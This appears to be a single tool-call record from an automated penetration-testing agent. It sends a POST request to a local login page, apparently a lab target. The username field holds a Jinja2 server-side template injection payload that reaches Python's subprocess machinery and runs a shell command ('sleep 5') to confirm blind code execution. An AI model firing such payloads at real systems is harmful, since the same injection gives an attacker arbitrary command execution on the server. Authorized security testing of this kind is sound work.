# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~15s, 若响应时间\u003e5s则确认Jinja2模板正在评估输入但结果不回显(盲注可用); 若正常时间返回则该注入点可能未被模板引擎处理","directly_call_identifier":"ssti_time_blind_jinja2","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"username={{''.__class__.__mro__[1].__subclasses__()[408]('sleep 5',shell=True,stdout=-1).communicate()}}\u0026password=test","redirect-times":0,"show-request":"yes","timeout":15,"url":"http://127.0.0.1:32793/login"}}
```

